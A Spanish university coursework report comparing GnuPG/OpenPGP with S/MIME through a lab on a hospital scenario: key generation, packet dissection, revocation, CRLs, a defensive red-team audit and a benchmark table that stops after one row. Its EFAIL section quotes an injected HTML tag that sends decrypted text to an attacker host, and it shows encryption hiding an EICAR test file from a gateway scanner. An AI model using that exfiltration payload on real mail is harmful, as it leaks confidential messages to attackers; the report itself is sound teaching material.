# Departamento de Lenguajes y Sistemas Informáticos
### E.T.S. Ingeniería Informática — Universidad de Sevilla
Avda. Reina Mercedes s/n. 41012 Sevilla | Tel: +34 954 557 139 | Web: [www.lsi.us.es](https://www.lsi.us.es)  
**Asignatura:** Seguridad en Sistemas Informáticos y en Internet (Curso Académico 2026 / 2027)

---

# CAI 4. TRABAJO PRÁCTICO SOBRE SEGURIDAD: AUDITORÍA Y ANÁLISIS EXPERIMENTAL DE GNUPG (OPENPGP) FRENTE A S/MIME (PKCS#7/CMS)
## Criptografía Híbrida, Sobre Digital, Modelos de Confianza (Web of Trust vs. PKI X.509v3), Auditoría Red Team (EFAIL, Key Spoofing, Fuga de Metadatos) e Integración Antivirus Post-Descifrado

| Metadato Institucional | Detalle Oficial del Trabajo (CAI-4) |
| :--- | :--- |
| **Equipo Responsable** | **Security Team 3 (ST-3 / Grupo 3)** |
| **Autores / Analistas** | **Kleber Leonardo de Carvalho** · **Paula Benítez** · **Luigui Juan Guillermo Ramos** |
| **Herramientas Auditadas** | **GnuPG v2.4.9 (OpenPGP RFC 4880 / RFC 9580)** y **OpenSSL v4.1.0 CMS/S/MIME (RFC 8551 / PKCS#7)** |
| **Bloque Temático SSII** | Tema 2 (*Integridad y Firma Digital*) y Tema 3 (*Confidencialidad, Criptografía Híbrida y Correo Seguro — Parte 4*) |
| **Fecha de Entrega / Exposición** | Entrega límite: **25/11/2026 (23:59h)** · Exposición en clase y deliberación por cluster: **27/11/2026 (10:30h)** |
| **Extensión Normativa** | **Máximo 15 páginas** (Documento principal auto-contenido para revisión por pares del Cluster; Anexos separados) |
| **Paquete Entregable** | `ST-3-CAI4-Informe.pdf` (Principal) · `ST-3-CAI4-Presentacion.pdf` (Diapositivas) · `ST-3-CAI4-Anexos.pdf` · `laboratorio/` |

---

## 1. Resumen Ejecutivo y Justificación Temática

El correo electrónico tradicional basado en el protocolo **SMTP (Simple Mail Transfer Protocol, RFC 5321)** carece por diseño de mecanismos nativos de confidencialidad extremo a extremo (E2EE), integridad de contenido y autenticación criptográfica del remitente. Como se expone en el **Tema 3 (Confidencialidad de la Información — Parte 4: Protocolos Seguros)** de la asignatura, un mensaje SMTP atraviesa múltiples agentes de transferencia intermedios (*MTAs / Relays*) en texto en claro; aunque el salto de red utilice TLS oportunista (*STARTTLS*), el contenido queda expuesto en memoria y disco de cada servidor intermedio, vulnerando la confidencialidad, permitiendo modificaciones silenciosas y facilitando la suplantación de identidad (*email spoofing*).

Para resolver esta deficiencia estructural sin sustituir la infraestructura SMTP existente, la industria y la comunidad criptográfica desarrollaron dos estándares basados en el concepto de **Sobre Digital (*Digital Envelope*)** mediante criptografía híbrida:

1. **OpenPGP / GnuPG (GNU Privacy Guard, RFC 4880 / RFC 9580):** Heredero libre del sistema *PGP (Pretty Good Privacy)* diseñado por Phil Zimmermann en 1991. Opera bajo un modelo de gestión de claves descentralizado denominado **Red de Confianza (*Web of Trust*, WoT)** o validación por huella criptográfica (*Fingerprint / TOFU*).
2. **S/MIME (Secure/Multipurpose Internet Mail Extensions, RFC 8551 / PKCS#7 / CMS RFC 5652):** Concebido como el estándar corporativo e industrial para organizaciones con gran volumen de usuarios, apoyado en una **Infraestructura de Clave Pública (PKI) jerárquica** con certificados **X.509v3** y listas de revocación (**CRL / OCSP**).

> [!IMPORTANT]
> **Aportación Práctica del Security Team 3 en la CAI-4:** Este trabajo trasciende la descripción teórica de los estándares y despliega un **laboratorio criptográfico y forense 100% reproducible en Linux (`laboratorio/run_all_tests.py`)** sobre un caso de uso hospitalario crítico (transmisión de biopsias oncológicas e informes clínicos). Se ejecutan y auditan empíricamente: **(1)** la disección a nivel de bit y paquete de sobres digitales OpenPGP (`Ed25519/Cv25519 + AES-256 + ZLIB`) y S/MIME (`RSA-3072 + CMS EnvelopedData`); **(2)** la gestión de crisis por compromiso de clave privada mediante certificados de revocación PGP frente a listas CRL X.509; **(3)** una auditoría **Red Team** de cuatro vectores reales (**Sniffing SMTP y fuga de cabeceras**, **Key Spoofing en Web of Trust**, **Maleabilidad CBC/CFB / EFAIL CVE-2017-17688** y **Evasión de antivirus perimetral mediante malware cifrado**); y **(4)** la implementación **Blue Team** de un *hook* post-descifrado compatible con **ClamAV** (solución propuesta explícitamente en la transparencia 17 del Tema 3 Parte 4) junto con un *benchmarking* cuantitativo de latencia y sobrecarga (*overhead*) desde 10 KB hasta 5 MB.

---

## 2. Fundamentos Teóricos, Arquitectura Criptográfica y Marco Legal

### 2.1. El Paradigma del Sobre Digital (*Digital Envelope*) y la Criptografía Híbrida

Tal como establecen las transparencias de **Tema 3 — Parte 1 (Cifrado Simétrico)** y **Tema 3 — Parte 2 (Criptografía de Clave Pública)**, los algoritmos asimétricos (RSA, ElGamal, ECC) resuelven el problema de distribución de claves y permiten la firma digital, pero son entre 100 y 1.000 veces más costosos computacionalmente que los cifradores simétricos por bloques o flujo (AES, Camellia, ChaCha20). El **Sobre Digital** combina lo mejor de ambos mundos en una tubería criptográfica de cinco etapas desde el emisor (*A*) hacia el receptor (*B*):

```text
  1. Firma Digital:   σ_A = Sign(K_priv_A, Hash_SHA512(M))
  2. Compresión:      P   = Compress_ZLIB(M || σ_A)
  3. Sobre Digital:   E   = < Enc_AES256(K_sim, P) [SEIPD] ,  Enc_Asim(K_pub_B, K_sim) [PKESK] >
```

```mermaid
flowchart LR
    A[Emisor] --> B[Canal] --> C[Receptor]
```

1. **Resumen y Firma Digital (Integridad, Autenticación y No Repudio):** Se calcula el compendio criptográfico del mensaje mediante una función hash resistente a colisiones (**SHA-256 / SHA-512**, tras la rotura de colisiones en SHA-1 por Google/CWI documentada en el *Tema 2 — Parte 2, pág. 6*) y se firma con la clave privada del remitente (`K_priv,A`).
2. **Compresión Pre-Cifrado (Exclusivo por defecto en OpenPGP):** En OpenPGP (*Tema 3 — Parte 4, pág. 6*), el mensaje junto con su firma se comprime (`ZIP`, `ZLIB` o `BZIP2`) **antes** de cifrar. Esto cumple un doble propósito criptográfico: reduce el tamaño de transmisión y **elimina la redundancia estadística del lenguaje natural**, dificultando ataques de criptoanálisis diferencial o de texto plano conocido. *(Nota técnica: un dato ya cifrado presenta entropía máxima de ~8,0 bits/byte y es incompresible; por ello la compresión debe preceder siempre al cifrado).*
3. **Cifrado Simétrico con Clave de Sesión Efímera (`K_sim`):** El motor genera mediante un CSPRNG una clave secreta de un solo uso (en PGP original de 1991 era **IDEA** de 128 bits; en GnuPG moderno y S/MIME actual es **AES-256**).
4. **Encapsulamiento Asimétrico de la Clave de Sesión:** La clave efímera `K_sim` se cifra con la clave pública del destinatario (`K_pub,B`) mediante **RSA** (`KeyTransRecipientInfo`) o acuerdo **ECDH sobre Curve25519** (`PKESK`). Si hay *N* destinatarios, el cuerpo del mensaje se cifra **una sola vez** con `K_sim`, y únicamente se añaden *N* pequeños paquetes de cabecera con `K_sim` cifrada para cada receptor.
5. **Codificación de Transporte (ASCII Armor / Base64 MIME):** Para atravesar pasarelas SMTP de 7 bits sin corrupción binaria, el criptograma se codifica en Base64 (*Radix-64* con suma CRC24 en OpenPGP, o bloques MIME `application/pkcs7-mime` en S/MIME).

### 2.2. Contraste Arquitectónico: OpenPGP (GnuPG) frente a S/MIME (CMS/PKCS#7)

Aunque ambos implementan el sobre digital, difieren radicalmente en su modelo de gobierno de identidad, formato binario y ciclo de vida, como se sintetiza en la siguiente matriz técnica fundamentada en el **Tema 3 — Parte 4 (págs. 4–17)**:

| Dimensión Técnica | OpenPGP / GnuPG (`gpg` v2.4.9) | S/MIME v4.0 (`openssl cms` v4.1.0) |
| :--- | :--- | :--- |
| **Estándares de Referencia** | IETF **RFC 4880** (y actualización **RFC 9580** / Crypto-Refresh) | IETF **RFC 8551** (Mensaje) y **RFC 5652** (CMS / PKCS#7) |
| **Modelo de Confianza** | **Descentralizado (*Web of Trust* / TOFU):** Confianza mutua mediante firma cruzada de claves públicas y verificación de *Fingerprint*. | **Jerárquico Centralizado (PKI X.509v3):** Confianza delegada en una Autoridad de Certificación Raíz (Root CA) e Intermedias. |
| **Formato de Empaquetado** | Secuencia binaria de paquetes etiquetados RFC 4880 (`Tag 1 PKESK`, `Tag 18 SEIPD`, `Tag 8 Compressed`, `Tag 4/2 Sig`) o ASCII Armor (`.asc`). | Estructura **ASN.1 DER / BER** encapsulada en entidades MIME (`multipart/signed`, `application/pkcs7-mime; smime-type=enveloped-data`). |
| **Compresión Integrada** | **Sí (Nativa antes del cifrado):** Algoritmos `ZLIB`, `ZIP`, `BZIP2`. Reduce drásticamente el tamaño incluso tras armadura Base64. | **No por defecto en CMS estándar:** El firmado anidado en cifrado (`sign-then-encrypt`) aplica doble codificación Base64 MIME (+83% tamaño). |
| **Algoritmos Asimétricos** | **EdDSA (Ed25519)** + **ECDH (Cv25519)** por defecto en GnuPG 2.4; soporte para RSA-3072/4096 y NIST P-256/P-384. | **RSA (2048/3072/4096)** predominante en entornos corporativos; soporte creciente para **ECDSA / ECDH (P-256/P-384)** y Ed25519. |
| **Protección de Integridad del Criptograma** | Paquete **SEIPD v1 (Tag 18)** con **MDC (Modification Detection Code - Tag 19 SHA-1)** o **SEIPD v2 (AEAD OCB/EAX)**. | Autenticación mediante firma interna PKCS#7 (`SignedData`) y cifrado autenticado **CMS AuthEnvelopedData (`AES-256-GCM`)**. |
| **Mecanismo de Revocación** | **Certificado de Revocación (`--gen-revoke`):** El propietario (o revocador designado) publica el bloque `.rev` en servidores de claves / WKD. | **CRL (Certificate Revocation List) y OCSP:** La CA publica listas firmadas de números de serie revocados consultables en tiempo real. |
| **Integración en Clientes (MUAs)** | Nativa en **Thunderbird** (v78+, sucesor de *Enigmail*), **Mailvelope** (Firefox/Chrome), KMail, Apple Mail (GPGTools), Claws Mail. | **Nativa out-of-the-box** en Microsoft Outlook, Apple Mail (macOS/iOS), Mozilla Thunderbird y gateways de correo empresariales. |

### 2.3. Marco Jurídico y Normativo en España y la Unión Europea

El **Tema 3 — Parte 4 (Transparencia 15: Aspectos Legales de la Confidencialidad)** subraya que la protección criptográfica del correo electrónico no es solo una medida técnica, sino una garantía de derechos fundamentales y cumplimiento legal:

* **Constitución Española (Artículo 18.3 y 18.4):** Garantiza el derecho al honor, a la intimidad y el **secreto de las comunicaciones** (especialmente postales, telegráficas y telefónicas/electrónicas), mandatando que la ley limite el uso de la informática para preservar el pleno ejercicio de los derechos de los ciudadanos.
* **Código Penal Español (Artículo 197.1 — Delitos de descubrimiento y revelación de secretos):** Castiga con penas de **prisión de 1 a 4 años y multa de 12 a 24 meses** a quien, para descubrir los secretos o vulnerar la intimidad de otro sin su consentimiento, se apodere de sus mensajes de correo electrónico o intercepte sus telecomunicaciones.
* **RGPD (Reglamento UE 2016/679, Art. 32) y ENS (Real Decreto 311/2022):** Exigen el **cifrado de datos personales de categoría especial** (como datos de salud hospitalarios, Art. 9 RGPD) tanto en reposo como en tránsito (`[mp.info.3]` y `[mp.com.2]` del Esquema Nacional de Seguridad en categoría ALTA), así como la firma electrónica cualificada/avanzada (**Reglamento eIDAS**) para garantizar la trazabilidad y el no repudio.

---

## 3. Diseño del Laboratorio Experimental y Metodología de Pruebas

Para evaluar empíricamente ambas herramientas en igualdad de condiciones, el **Security Team 3** ha desarrollado una suite automatizada en Python (`laboratorio/run_all_tests.py`) que orquesta los binarios nativos del sistema (**GnuPG v2.4.9 / libgcrypt 1.12.4** y **OpenSSL v4.1.0**) sobre un escenario clínico realista del **Hospital Universitario US**:

* **Actor Emisor (A):** `Dr. Carlos Mendoza (Direccion Medica) <cmendoza@hospital-us.es>` — Remite resultados genómicos confidenciales (`EXP-2026-99482`, mutación *EGFR Exón 19*) y autorizaciones médicas firmadas.
* **Actora Receptora (B):** `Dra. Elena Vazquez (Laboratorio Genetica) <evazquez@hospital-us.es>` — Recibe, descifra y valida criptográficamente el origen, la integridad y la vigencia de las credenciales del emisor.
* **Actor Adversario (M - Red Team):** `Mallory` — Ejecuta interceptación de tráfico en tránsito, inyección de claves falsas (*Key Spoofing*), manipulación de bits sobre el criptograma (*Bit-Flipping / EFAIL*) e inyección de malware cifrado.

```mermaid
flowchart TD
    ORCH[Orquestador] --> L1[Lab 1]
```

---

## 4. Desarrollo Práctico I: Ciclo de Vida OpenPGP con GnuPG (`01_openpgp_gnupg_lab.py`)

### 4.1. Generación de Pares de Claves (Curvas Elípticas Ed25519/Cv25519 frente a RSA-3072)

Siguiendo lo estudiado en el **Tema 3 — Parte 2 (pág. 16: Criptografía de Curvas Elípticas)**, las curvas elípticas ofrecen un nivel de seguridad equivalente o superior a RSA con claves mucho más cortas y menor coste computacional. En nuestro laboratorio generamos para el Dr. Carlos Mendoza y la Dra. Elena Vázquez claves primarias de certificación y firma **Ed25519 (EdDSA, 256 bits)** con subclaves de cifrado **Curve25519 (ECDH Cv25519, 256 bits)**, y adicionalmente una clave **RSA-3072** para contrastar tiempos reales de generación de primos:

```bash
# Generación desatendida de clave primaria Ed25519 (Certificación + Firma) y subclave Cv25519 (Cifrado ECDH)
$ gpg --batch --passphrase "" --quick-generate-key \
      "Dr. Carlos Mendoza (Direccion Medica) <cmendoza@hospital-us.es>" ed25519 cert,sign 1y
$ gpg --batch --passphrase "" --quick-add-key 17163393CD19842EC1DF121DA814F04A062897B3 cv25519 encr 1y
```

* **Resultado Empírico de Generación:** La generación del par completo **ECC (`Ed25519` + `Cv25519`)** requirió únicamente **42,83 ms**, mientras que la generación del par **RSA-3072** consumió **214,58 ms** (**5,01 veces más lento** debido al test de primalidad de Miller-Rabin sobre enteros de 1.536 bits).
* **Huellas Digitales (*Fingerprints* SHA-1 de 160 bits / 40 hex) generadas en el laboratorio:**
  * **Emisor (Dr. Carlos Mendoza):** `17163393CD19842EC1DF121DA814F04A062897B3` (Subclave cifrado `Cv25519`: `6897E17F75F054EC`)
  * **Receptora (Dra. Elena Vázquez):** `0131EE2ECB17928CA60F73842969DBA2D3F9C957` (Subclave cifrado `Cv25519`: `8C31DDEDE8274B11`)

### 4.2. Establecimiento de la Red de Confianza (*Web of Trust*)

Como señala el **Tema 3 — Parte 2 (pág. 18: Problemas de la Criptografía Asimétrica)**, *"las claves públicas deberían ser autenticadas: no podemos estar seguros absolutamente de que una clave pública pertenece a una entidad particular"*. En OpenPGP no existe una CA obligatoria; cada usuario actúa como autoridad certificadora al verificar en persona o por canal seguro el *fingerprint* de su interlocutor y firmar su clave pública (`gpg --quick-sign-key`):

```text
$ gpg --list-sigs 17163393CD19842EC1DF121DA814F04A062897B3
pub   ed25519 2026-11-20 [SC] [expires: 2027-11-20]
      17163393CD19842EC1DF121DA814F04A062897B3
uid           [  full  ] Dr. Carlos Mendoza (Direccion Medica) <cmendoza@hospital-us.es>
sig 3        A814F04A062897B3 2026-11-20  [self-signature]
sig          2969DBA2D3F9C957 2026-11-20  Dra. Elena Vazquez (Laboratorio Genetica) <evazquez@hospital-us.es>
sub   cv25519 2026-11-20 [E] [expires: 2027-11-20]
sig          A814F04A062897B3 2026-11-20  [self-signature]
```

Al estar firmada la clave de Carlos por la clave con confianza definitiva (*ultimate trust*) de Elena (`2969DBA2D3F9C957`), el motor de cálculo de validez de GnuPG (`trustdb.gpg`) eleva automáticamente el nivel de validez del UID de Carlos a **`[ full ]`**, habilitando el cifrado y la validación desatendida sin alertas de suplantación.

### 4.3. Construcción y Disección Forense de Paquetes RFC 4880 del Sobre Digital

Ejecutamos el comando de construcción del sobre digital combinando firma `EdDSA + SHA-512`, compresión `ZLIB` y cifrado simétrico `AES-256` con clave de sesión envuelta mediante `ECDH Cv25519`:

```bash
$ gpg --batch --yes --armor --sign --encrypt \
      --local-user 17163393CD19842EC1DF121DA814F04A062897B3 \
      --recipient  0131EE2ECB17928CA60F73842969DBA2D3F9C957 \
      --cipher-algo AES256 --digest-algo SHA512 --compress-algo ZLIB \
      -o correo_clinico_confidencial.txt.asc correo_clinico_confidencial.txt
```

Al inspeccionar el archivo resultante (`1.260 bytes` en armadura ASCII a partir de un original de `784 bytes`) mediante `gpg --list-packets -vv`, obtenemos la anatomía exacta de 6 paquetes anidados definida en el estándar **RFC 4880**:

| Offset | Tag RFC 4880 | Nombre del Paquete | Contenido Criptográfico Extraído en el Laboratorio (`--list-packets -vv`) |
| :---: | :---: | :--- | :--- |
| `off=0` | **Tag 1 (`PKESK`)** | *Public-Key Encrypted Session Key* | `version 3, algo 18 (ECDH Cv25519), keyid 8C31DDEDE8274B11`. Contiene el punto efímero ECDH (`263 bits`) y la clave de sesión AES-256 envuelta (`392 bits`). |
| `off=96` | **Tag 18 (`SEIPD`)** | *Symmetrically Encrypted Integrity Protected Data* | `mdc_method: 2 (SHA-1 MDC)`. Contenedor cifrado con `AES256.CFB` que encapsula de forma opaca los paquetes de compresión, datos literales y firma. |
| `off=117` | **Tag 8 (`Compressed`)** | *Compressed Data Packet* | `algo=2 (ZLIB deflate)`. Comprime el flujo interior antes de aplicar AES-256. |
| `off=119` | **Tag 4 (`One-Pass Sig`)** | *One-Pass Signature Packet* | `sigclass 0x00, digest 10 (SHA-512), pubkey 22 (EdDSA), keyid A814F04A062897B3`. Permite al receptor calcular el hash SHA-512 en una sola pasada mientras lee el texto. |
| `off=134` | **Tag 11 (`Literal`)** | *Literal Data Packet* | `mode b (binary), name="correo_clinico_confidencial.txt", raw data: 784 bytes`. El correo clínico original con el diagnóstico de biopsia molecular. |
| `off=958` | **Tag 2 (`Signature`) + Tag 19 (`MDC`)** | *Signature Packet & Modification Detection Code* | Firma matemática Ed25519 (`plen=117 bytes`) sobre el resumen SHA-512 del mensaje + Paquete `MDC` de 20 bytes que sella la integridad de todo el criptograma AES-256. |

### 4.4. Gestión de Crisis: Compromiso de Clave Privada y Certificado de Revocación

El **Tema 3 — Parte 2 (pág. 18, punto 2)** advierte sobre el escenario en que *"un atacante determina la clave privada de una entidad"*. En OpenPGP, GnuPG pre-genera en `openpgp-revocs.d/<FPR>.rev` un **Certificado de Revocación** blindado con un carácter `:` inicial para evitar importaciones accidentales. En el paso 6 del Laboratorio 1 activamos e importamos dicho certificado sobre un anillo verificador:

```text
$ gpg --import carlos_revocation_cert.asc && gpg --list-keys --with-colons 17163393CD19842EC1DF121DA814F04A062897B3
pub:r:255:22:A814F04A062897B3:1795170150:1826706150::-:::sc::ed25519:::0:
```

El estado de la clave pasa instantáneamente de `pub:f:` (*full validity*) a **`pub:r:` (*revoked*)**, impidiendo cualquier nuevo cifrado hacia esa clave e invalidando firmas posteriores a la fecha de revocación.

---

## 5. Desarrollo Práctico II: Jerarquía PKI X.509v3 y S/MIME (`02_smime_pki_lab.py`)

### 5.1. Despliegue de Autoridad de Certificación (Root CA) y Emisión de Certificados S/MIME

Tal como se describe en el **Tema 3 — Parte 4 (Transparencias 5 y 16: Correo Electrónico S/MIME)**, S/MIME es la versión industrial pensada para grandes organizaciones y se apoya en certificados **X.509v3** bajo el estándar **PKCS / CMS**. En el Laboratorio 2 desplegamos una Autoridad de Certificación Raíz corporativa (`CN=Hospital US Corporate Root CA`, RSA-3072) y emitimos certificados de usuario con las extensiones críticas exigidas por el perfil S/MIME:

* `basicConstraints = CA:FALSE`
* `keyUsage = critical, digitalSignature, nonRepudiation, keyEncipherment, dataEncipherment`
* `extendedKeyUsage = emailProtection` (OID `1.3.6.1.5.5.7.3.4`)

### 5.2. Firma Digital `multipart/signed` y Sobre Digital `pkcs7-envelopedData`

En S/MIME, para garantizar simultáneamente **No Repudio** (firma persistente incluso tras el descifrado) y **Confidencialidad** (sobre digital), se aplica el patrón **`Sign-then-Encrypt`** mediante dos operaciones encadenadas de `openssl cms`:

```bash
# 1. Firma digital S/MIME (Genera entidad MIME multipart/signed con firma PKCS#7 SHA-256 adjunta)
$ openssl cms -sign -in mensaje_smime_original.txt -signer carlos.crt -inkey carlos.key \
              -out mensaje_firmado.eml -md sha256
# 2. Sobre Digital S/MIME (Cifra toda la entidad firmada con AES-256-CBC y envuelve la clave con RSA-3072 de Elena)
$ openssl cms -encrypt -AES-256-CBC -in mensaje_firmado.eml -out sobre_digital_smime.eml elena.crt
```

![Evidencia 2: Disección Forense de Paquetes RFC 4880 OpenPGP vs Estructura ASN.1 CMS/PKCS#7 en S/MIME](evidencias/evidencia_2_diseccion_paquetes_rfc4880_cms.png)

Al inspeccionar la estructura **ASN.1** del sobre S/MIME (`openssl cms -in sobre_digital_smime.eml -cmsout -print`, mostrada en la **Evidencia B** de la figura superior), verificamos cómo el bloque `CMS_ContentInfo` de tipo `pkcs7-envelopedData (1.2.840.113549.1.7.3)` contiene:

1. **`recipientInfos` (`d.ktri - KeyTransRecipientInfo`):** Identifica de forma inequívoca el certificado de la Dra. Elena Vázquez mediante la tupla `issuer` (`Hospital US Corporate Root CA`) + `serialNumber` (`4097` / `0x1001`), seguida del campo `encryptedKey` de `384 bytes` (`3072 bits`) que transporta la clave de sesión AES-256 cifrada con `rsaEncryption`.
2. **`encryptedContentInfo`:** Declara el algoritmo simétrico `aes-256-cbc (2.16.840.1.101.3.4.1.42)`, el vector de inicialización (IV de 16 bytes) y el bloque `encryptedContent` que oculta tanto el texto del correo como la firma digital y el certificado X.509 adjunto del remitente.

### 5.3. Revocación Centralizada mediante Lista CRL X.509 (`-crl_check`)

A diferencia de OpenPGP (donde la revocación depende de que los interlocutores sincronicen servidores de claves), en una PKI corporativa el administrador de seguridad revoca centralizadamente el certificado de un empleado dado de baja o comprometido y publica una **CRL (Certificate Revocation List)** firmada por la CA:

```bash
$ openssl ca -config openssl_smime.cnf -revoke carlos.crt
$ openssl ca -config openssl_smime.cnf -gencrl -out hospital_root.crl
$ openssl cms -verify -crl_check -in mensaje_descifrado_firmado.eml -CAfile ca_with_crl.pem
CMS Verification failure
8010018A897F0000:error:17000064:CMS routines:cms_signerinfo_verify_cert:certificate verify error:
crypto/cms/cms_smime.c:329:Verify error: certificate revoked
```

El código de retorno `4` y la traza `Verify error: certificate revoked` demuestran el bloqueo determinista e inmediato en toda la organización en cuanto la CRL se actualiza.

---

## 6. Desarrollo Práctico III: Auditoría Red Team de Vulnerabilidades y Defensas Blue Team (`03_redteam_auditoria_ataques.py`)

Siguiendo el enfoque de evaluación práctica de seguridad de la asignatura, sometimos ambas implementaciones a cuatro pruebas de intrusión y análisis forense documentadas en las transparencias del **Tema 3 — Parte 4 (págs. 10, 17 y 18)**.

![Evidencia 3: Resultados de la Auditoría Red Team (Entropía de Shannon, Key Spoofing, EFAIL/MDC y Malware ClamAV)](evidencias/evidencia_3_auditoria_redteam_efail_clamav.png)

### 6.1. Auditoría 3.1: Sniffing de Red (Wireshark), Entropía de Shannon y Fuga de Metadatos en Cabeceras

Como indica el **Tema 3 — Parte 4 (Transparencia 18: Analizadores de Protocolos de Red — Wireshark)**, un CISO utiliza analizadores de paquetes para auditar si viaja información sensible sin cifrar. Calculamos la **Entropía de Shannon** (`H(X) = -Σ P(x_i)·log2(P(x_i))`, medida en `bits/byte` dentro del rango `[0, 8]`) y buscamos cadenas clínicas críticas (`EGFR`, `EXP-2026-99482`) sobre los tres flujos capturados:

* **Correo SMTP en Texto Plano:** Entropía **H = 5,3562 bits/byte**. Expone el **100% de los términos clínicos sensibles** en cualquier salto de red.
* **Sobre Digital OpenPGP (Binario `.gpg`):** Entropía **H = 7,7703 bits/byte** (y **0/3 fugas en el cuerpo**).
* **Sobre Digital S/MIME (Binario `.der`):** Entropía **H = 7,9478 bits/byte** (prácticamente indistinguible del ruido aleatorio ideal de **8,0000 bits/byte** y **0/3 fugas en el cuerpo**).

> [!WARNING]
> **Hallazgo Forense Crítico — Fuga de Metadatos en Cabeceras MIME/SMTP:** Tanto OpenPGP como S/MIME cifran el **cuerpo MIME** del mensaje, pero dejan en texto en claro las cabeceras de enrutamiento y presentación (`From:`, `To:`, `Date:` y muy especialmente **`Subject:`**). Si un médico escribe `Subject: Biopsia Positiva EGFR Paciente Juan Pérez`, un atacante que capture tráfico con **Wireshark** conocerá el diagnóstico sin necesidad de romper AES-256. **Mitigación Blue Team:** Activar el estándar **Protected Headers / Memory Hole (RFC 9787)** (soportado en Thunderbird moderno), que encapsula las cabeceras reales dentro del bloque firmado/cifrado y reemplaza el asunto externo por `Subject: ...` o `Subject: [Mensaje Cifrado]`.

### 6.2. Auditoría 3.2: Ataque de Suplantación de Identidad (*Key Spoofing*) en la Web of Trust

El atacante (`Mallory`) genera un par de claves Ed25519/Cv25519 legítimo en estructura matemática, pero usurpando el User ID exacto del director médico: `Dr. Carlos Mendoza (Direccion Medica) <cmendoza@hospital-us.es>` (Key ID `148247897AEFE098`), e inyecta su clave pública en el directorio o servidor de claves.

* **Resultado de la Prueba:** Cuando la víctima importa la clave de Mallory pero mantiene la política de confianza estricta por defecto de GnuPG (`--trust-model pgp` o `tofu+pgp`), el intento de cifrar información confidencial hacia esa clave **es abortado inmediatamente por GnuPG**:

```text
gpg: 148247897AEFE098: There is no assurance this key belongs to the named user
gpg: correo_clinico_confidencial.txt: encryption failed: Unusable public key
```

* **Lección de Seguridad:** El ataque de *Key Spoofing* solo triunfa cuando desarrolladores o scripts automatizados invocan erróneamente el flag inseguro `--trust-model always` (o `--always-trust`), desactivando la verificación de la Web of Trust.

### 6.3. Auditoría 3.3: Maleabilidad Criptográfica, Vector EFAIL (CVE-2017-17688) y Defensa MDC (Tag 19)

En 2018, investigadores publicaron la vulnerabilidad **EFAIL** (conectada con el debate *"PGP encryption is broken"* citado en la **Transparencia 17 del Tema 3 — Parte 4**). EFAIL explotaba dos debilidades combinadas:

1. La **maleabilidad del modo de operación CFB (en OpenPGP) y CBC (en S/MIME)**: si un atacante intercepta un correo cifrado y conoce parte del texto plano (como las cabeceras estándar de un correo HTML), puede alterar bytes específicos del criptograma (*bit-flipping*) para inyectar una etiqueta HTML `<img src="https://atacante.com/exfiltrar?datos=...">` alrededor del bloque cifrado.
2. Si el cliente de correo descifraba mensajes sin verificar el código de detección de modificaciones (**MDC**) y cargaba recursos externos HTML automáticamente, el propio cliente de la víctima enviaba el texto descifrado al servidor del atacante.

En nuestra prueba **Auditoría 3.3**, ejecutamos una modificación quirúrgica de 1 byte (`^= 0x5A` en el offset `len - 25`) sobre el paquete `SEIPD` del correo OpenPGP e intentamos descifrarlo en el entorno de la Dra. Elena Vázquez:

* **Resultado Blue Team:** GnuPG v2.4.9 exige obligatoriamente el paquete **MDC (Tag 19 — Modification Detection Code)** o cifrado autenticado **AEAD (OCB / RFC 9580)**, detecta la alteración antes de entregar el flujo final y aborta con código de salida `2` (`incorrect data check / bad MDC`), neutralizando por completo la maleabilidad del criptograma.

### 6.4. Auditoría 3.4: Evasión de Antivirus Perimetral por Malware Cifrado e Integración de ClamAV

La **Transparencia 17 del Tema 3 — Parte 4** identifica un problema operativo crucial en entornos corporativos:

> *"Problemas en Correo Electrónico: Código Malicioso en correos, posible solución integrar Clam-AV."*

¿Por qué el correo cifrado con PGP o S/MIME supone un desafío para la detección de malware? Porque **el cifrado extremo a extremo ciega a los cortafuegos y pasarelas antivirus perimetrales (Gateways SMTP / SEG)**: el servidor de correo intermedio no posee la clave privada de la Dra. Elena Vázquez, por lo que solo ve un bloque opaco de alta entropía (~7,8 bits/byte).

Para demostrarlo empíricamente en la **Auditoría 3.4**:

1. Empaquetamos la firma estándar internacional de prueba antivirus **EICAR (`Win.Test.EICAR_HDB-1`, SHA-256 `275a021b...651fd0f`)** simulando un adjunto malicioso (`adjunto_factura_maliciosa.bin`) y lo ciframos con la clave pública `Cv25519` de Elena (`adjunto_factura_maliciosa.bin.asc`).
2. **Escaneo en el Gateway SMTP Perimetral (Tráfico en Tránsito):** El escáner perimetral analiza el mensaje cifrado y devuelve **`Detección = False (0% visibilidad / 100% evasión perimetral)`**, ya que ningún byte de la firma EICAR existe en el criptograma AES-256.
3. **Solución Blue Team Implementada (Hook Post-Descifrado con Motor ClamAV en Endpoint/MUA):** Implementamos en el laboratorio un *pipeline* de inspección post-descifrado que intercepta el archivo inmediatamente después de que `gpg --decrypt` lo reconstruye en un directorio temporal aislado (`tmpfs` sin permisos de ejecución `noexec`) y lanza el motor de firmas **ClamAV**:

```text
[ALERTA CLAMAV-HOOK] Malware detectado tras descifrado OpenPGP!
  Archivo: adjunto_descifrado_endpoint.bin
  Firma: Win.Test.EICAR_HDB-1 (SHA-256: 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f)
  Acción: BLOQUEADO Y MOVIDO A CUARENTENA antes de ejecución por el cliente de correo.
```

De este modo se preserva la confidencialidad extremo a extremo en la red sin renunciar a la protección antimalware en el puesto de trabajo.

---

## 7. Benchmarking Cuantitativo y Análisis Comparativo (`04_benchmark_y_evidencias.py`)

Para evaluar la escalabilidad y eficiencia real de ambas herramientas al cifrar adjuntos clínicos de distinto volumen (**10 KB, 100 KB, 1.000 KB [1 MB] y 5.000 KB [5 MB]**), ejecutamos el banco de pruebas `04_benchmark_y_evidencias.py`. Los resultados empíricos obtenidos se recogen en la siguiente tabla y en la **Evidencia 1**:

| Tamaño Original Payload | OpenPGP (ECC + AES256 + ZLIB) T. Firma+Cifr. | OpenPGP (ECC + AES256 + ZLIB) T. Desc.+Verif. | S/MIME (RSA3072 + AES256-CBC) T. Firma+Cifr. | S/MIME (RSA3072 + AES256-CBC) T. Desc.+Verif. | Tamaño Final OpenPGP (Con ZLIB) | Tamaño Final OpenPGP (Sin Compr.) | Tamaño Final S/MIME CMS (`Sign+Enc`) |
| :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **10 KB** (`10.240 B`) | **5,67 ms** | **6,75 ms** | 12,97 ms | 10,43 ms | **691 B** (`6,7%`) | 14.337 B (`140,0%`) | 23.781 B (`232,2%`) |
